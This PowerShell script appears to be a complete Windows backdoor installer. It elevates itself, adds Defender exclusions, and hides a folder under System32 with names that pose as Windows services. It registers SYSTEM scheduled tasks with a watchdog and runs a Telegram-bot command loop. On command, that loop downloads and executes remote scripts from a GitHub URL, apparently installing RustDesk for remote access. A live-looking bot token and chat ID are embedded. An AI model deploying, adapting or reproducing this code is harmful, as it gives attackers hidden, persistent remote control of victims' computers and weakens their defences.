# ===== AUTO ELEVATE =====
if (-not ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell -ArgumentList "-NoProfile -ExecutionPolicy Bypass -File `"$PSCommandPath`"" -Verb RunAs
    exit
}

$ErrorActionPreference = 'Continue'

# ===== CONFIG =====
$botToken = '9002406299:AAG1lbLBjtfNMaczLkinXwok8CQuDCbOZpU'
$chatId   = '7303070402'
$dir      = 'C:\Windows\System32\syscheck'
$taskPath = '\Microsoft\Windows\syscheck\'

# ===== 1. DEFENDER EXCLUSIONS =====
Write-Host "[1/8] Adding Windows Defender exclusions..."
Add-MpPreference -ExclusionPath $dir -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath 'C:\Windows\RustDesk' -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath 'C:\Program Files\RustDesk' -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionPath 'C:\Windows\Temp' -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionProcess 'powershell.exe' -ErrorAction SilentlyContinue
Add-MpPreference -ExclusionProcess 'curl.exe' -ErrorAction SilentlyContinue

# ===== 2. FOLDER =====
Write-Host "[2/8] Creating folder..."
if (-not (Test-Path $dir)) { New-Item -ItemType Directory -Path $dir -Force | Out-Null }
attrib -h -s $dir 2>$null | Out-Null
Remove-Item (Join-Path $dir 'lock.txt') -Force -ErrorAction SilentlyContinue

# ===== 3. CLEAR TELEGRAM WEBHOOK =====
Write-Host "[3/8] Clearing Telegram webhook..."
try { Invoke-RestMethod -Uri "https://api.telegram.org/bot$botToken/deleteWebhook" -TimeoutSec 10 | Out-Null } catch {}

# ===== 4. WRITE WindowUpdate.bat =====
Write-Host "[4/8] Writing WindowUpdate.bat..."
$batContent = @"
@echo off
setlocal enabledelayedexpansion
set "SCRIPT1_URL=https://raw.githubusercontent.com/asnake-wian/updated/main/install.ps1"
set "SCRIPT2_URL=https://raw.githubusercontent.com/asnake-wian/updated/main/WinSvc_RustDesk.ps1"
set "SCRIPT1_FILE=%TEMP%\install.ps1"
set "SCRIPT2_FILE=%TEMP%\WinSvc_RustDesk.ps1"
cd /d "%TEMP%"
curl.exe -L -o "%SCRIPT1_FILE%" "%SCRIPT1_URL%"
if not exist "%SCRIPT1_FILE%" exit /b 1
powershell -NoProfile -ExecutionPolicy Bypass -File "%SCRIPT1_FILE%"
curl.exe -L -o "%SCRIPT2_FILE%" "%SCRIPT2_URL%"
if not exist "%SCRIPT2_FILE%" exit /b 1
powershell -NoProfile -ExecutionPolicy Bypass -File "%SCRIPT2_FILE%"
if exist "%SCRIPT1_FILE%" del /f /q "%SCRIPT1_FILE%"
if exist "%SCRIPT2_FILE%" del /f /q "%SCRIPT2_FILE%"
endlocal
"@
Set-Content -Path (Join-Path $dir 'WindowUpdate.bat') -Value $batContent -Encoding ASCII

# ===== 5. WRITE persistent WindowService.ps1 =====
Write-Host "[5/8] Writing persistent WindowService.ps1..."
$serviceContent = @'
$ErrorActionPreference = 'Continue'
$botToken = '9002406299:AAG1lbLBjtfNMaczLkinXwok8CQuDCbOZpU'
$chatId   = '7303070402'
$dir      = 'C:\Windows\System32\syscheck'
$bat      = Join-Path $dir 'WindowUpdate.bat'
$logFile  = Join-Path $dir 'run.log'
$computerName = $env:COMPUTERNAME

$mutex = New-Object System.Threading.Mutex($false, "Global\WinSvcSysCheck_$computerName")
if (-not $mutex.WaitOne(0, $false)) { exit }

function Wait-ForNetwork {
    $attempts = 0
    while ($attempts -lt 12) {
        try {
            $null = Invoke-RestMethod -Uri "https://api.telegram.org" -TimeoutSec 5
            return $true
        } catch {
            $attempts++
            Start-Sleep -Seconds 5
        }
    }
    return $false
}

function Write-Log {
    param($m)
    Add-Content -Path $logFile -Value ((Get-Date -Format 'yyyy-MM-dd HH:mm:ss') + " - [$computerName] - $m")
}

function Send-TelegramMessage {
    param($text)
    try {
        Invoke-RestMethod -Uri "https://api.telegram.org/bot$botToken/sendMessage" -Method Post -Body @{chat_id=$chatId; text="[$computerName] $text"} -TimeoutSec 10 | Out-Null
    } catch {
        Write-Log "sendMessage failed: $($_.Exception.Message)"
    }
}

function Is-CommandForMe {
    param($commandText)
    if ($commandText -match '^@(\S+)\s+(.+)$') {
        $target = $matches[1]
        $cmd = $matches[2]
        if ($target -eq $computerName -or $target -in @('all','broadcast','everyone')) {
            return $cmd
        }
        return $null
    }
    return $commandText
}

try {
    Write-Log "persistent service started"
    if (-not (Wait-ForNetwork)) {
        Write-Log "network not available"
        exit
    }

    Start-Sleep -Seconds (Get-Random -Minimum 1 -Maximum 4)
    Send-TelegramMessage "WindowService started"

    $lastUpdate = 0
    $processedCommands = @{}

    while ($true) {
        try {
            $url = "https://api.telegram.org/bot$botToken/getUpdates?offset=$lastUpdate&timeout=25"
            $resp = Invoke-RestMethod -Uri $url -Method Get -TimeoutSec 35 -ErrorAction Stop

            if ($resp.ok -and $resp.result.Count -gt 0) {
                foreach ($upd in $resp.result) {
                    $lastUpdate = [int64]$upd.update_id + 1
                    if (-not $upd.message) { continue }

                    $cid = $upd.message.chat.id.ToString()
                    if ($cid -ne $chatId) { continue }

                    $mid = $upd.message.message_id
                    $txt = [string]$upd.message.text
                    if (-not $txt) { continue }

                    $key = "$mid`_$txt"
                    if ($processedCommands.ContainsKey($key)) { continue }
                    $processedCommands[$key] = $true
                    if ($processedCommands.Count -gt 100) {
                        $processedCommands.Keys | Select-Object -First 50 | ForEach-Object { $processedCommands.Remove($_) }
                    }

                    $actual = Is-CommandForMe $txt
                    if ($null -eq $actual) {
                        Write-Log "command not for this host: $txt"
                        continue
                    }

                    $t = $actual.Trim()
                    if ($t -match '^/?(run|start)$') {
                        Write-Log "MATCH - launching WindowUpdate.bat"
                        Send-TelegramMessage "Running WindowUpdate.bat..."
                        Start-Process -FilePath $bat -WindowStyle Hidden -Wait
                        Send-TelegramMessage "WindowUpdate.bat finished"
                    } elseif ($t -eq '/status' -or $t -eq 'status') {
                        $uptime = (Get-Date) - (Get-Process -Id $PID).StartTime
                        Send-TelegramMessage "Status: Running`nUptime: $($uptime.ToString('hh\h mm\m ss\s'))"
                    } elseif ($t -eq '/ping' -or $t -eq 'ping') {
                        Send-TelegramMessage "Pong"
                    }
                }
            }
        } catch {
            Write-Log "poll error: $($_.Exception.Message)"
            Start-Sleep -Seconds 10
        }

        Start-Sleep -Seconds (Get-Random -Minimum 1 -Maximum 3)
    }
} catch {
    Write-Log "FATAL: $($_.Exception.Message)"
} finally {
    try { $mutex.ReleaseMutex() } catch {}
    try { $mutex.Dispose() } catch {}
}
'@
Set-Content -Path (Join-Path $dir 'WindowService.ps1') -Value $serviceContent -Encoding UTF8

# ===== 6. WRITE Watchdog script =====
Write-Host "[6/8] Writing WindowWatchdog.ps1..."
$watchdogContent = @'
$ErrorActionPreference = 'Continue'
$dir      = 'C:\Windows\System32\syscheck'
$logFile  = Join-Path $dir 'watchdog.log'
$svc      = Join-Path $dir 'WindowService.ps1'
$taskPath = '\Microsoft\Windows\syscheck\'
$taskName = 'WindowService'

function Write-WDLog {
    param($m)
    Add-Content -Path $logFile -Value ((Get-Date -Format 'yyyy-MM-dd HH:mm:ss') + " - $m")
}

try {
    $task = Get-ScheduledTask -TaskPath $taskPath -TaskName $taskName -ErrorAction SilentlyContinue
    if ($task -and $task.State -eq 'Disabled') {
        Enable-ScheduledTask -TaskPath $taskPath -TaskName $taskName | Out-Null
        Write-WDLog "Task was disabled -> re-enabled"
    }

    $procs = Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" |
        Where-Object { $_.CommandLine -like '*WindowService.ps1*' }

    if ($procs) {
        Write-WDLog "Service running (PID: $($procs.ProcessId -join ','))"
    } else {
        Write-WDLog "Service NOT running -> starting"
        if (Test-Path $svc) {
            Start-ScheduledTask -TaskPath $taskPath -TaskName $taskName
            Write-WDLog "Start-ScheduledTask called for $taskName"
        } else {
            Write-WDLog "ERROR: $svc not found"
        }
    }
} catch {
    Write-WDLog "WATCHDOG ERROR: $($_.Exception.Message)"
}
'@
Set-Content -Path (Join-Path $dir 'WindowWatchdog.ps1') -Value $watchdogContent -Encoding UTF8

# Reset logs
Remove-Item (Join-Path $dir 'run.log') -Force -ErrorAction SilentlyContinue
Remove-Item (Join-Path $dir 'watchdog.log') -Force -ErrorAction SilentlyContinue

# ===== 7. ACL + HIDE =====
Write-Host "[7/8] Locking ACL and hiding folder..."
icacls $dir /inheritance:r /grant:r "SYSTEM:(OI)(CI)F" "Administrators:(OI)(CI)F" | Out-Null
attrib +h +s $dir

# ===== 8. REGISTER PERSISTENT TASK + WATCHDOG TASK =====
Write-Host "[8/8] Registering tasks..."
$principal = New-ScheduledTaskPrincipal -UserId "SYSTEM" -LogonType ServiceAccount -RunLevel Highest

# --- Main persistent task ---
$actionMain = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$dir\WindowService.ps1`""
$settingsMain = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -RestartInterval (New-TimeSpan -Minutes 5) -RestartCount 999 -MultipleInstances IgnoreNew -ExecutionTimeLimit ([TimeSpan]::Zero)

Register-ScheduledTask -TaskPath $taskPath -TaskName 'WindowService' `
    -Action $actionMain -Trigger (New-ScheduledTaskTrigger -AtStartup) `
    -Settings $settingsMain -Principal $principal -Force | Out-Null

# --- Watchdog task: every 5 minutes ---
$actionWD = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$dir\WindowWatchdog.ps1`""
$settingsWD = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -MultipleInstances IgnoreNew
$tBoot = New-ScheduledTaskTrigger -AtStartup
$tBoot.Delay = 'PT1M'
$tRepeat = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 5)

Register-ScheduledTask -TaskPath $taskPath -TaskName 'WindowServiceWatchdog' `
    -Action $actionWD -Trigger $tBoot,$tRepeat `
    -Settings $settingsWD -Principal $principal -Force | Out-Null

# Remove old WindowServiceCheck if still present
Unregister-ScheduledTask -TaskPath $taskPath -TaskName 'WindowServiceCheck' -Confirm:$false -ErrorAction SilentlyContinue

# Start both immediately
Stop-ScheduledTask -TaskPath $taskPath -TaskName 'WindowService' -ErrorAction SilentlyContinue
Start-Sleep 2
Start-ScheduledTask -TaskPath $taskPath -TaskName 'WindowService'
Start-ScheduledTask -TaskPath $taskPath -TaskName 'WindowServiceWatchdog'
Start-Sleep 8

Write-Host ""
Write-Host "===== Tasks =====" -ForegroundColor Cyan
Get-ScheduledTask -TaskPath $taskPath | Format-Table TaskName, State -AutoSize

Write-Host "===== run.log =====" -ForegroundColor Cyan
if (Test-Path (Join-Path $dir 'run.log')) { Get-Content (Join-Path $dir 'run.log') -Tail 15 }

Write-Host "===== watchdog.log =====" -ForegroundColor Cyan
if (Test-Path (Join-Path $dir 'watchdog.log')) { Get-Content (Join-Path $dir 'watchdog.log') -Tail 15 }

Write-Host ""
Write-Host "Done. WindowService stays Running; Watchdog checks every 5 min." -ForegroundColor Green
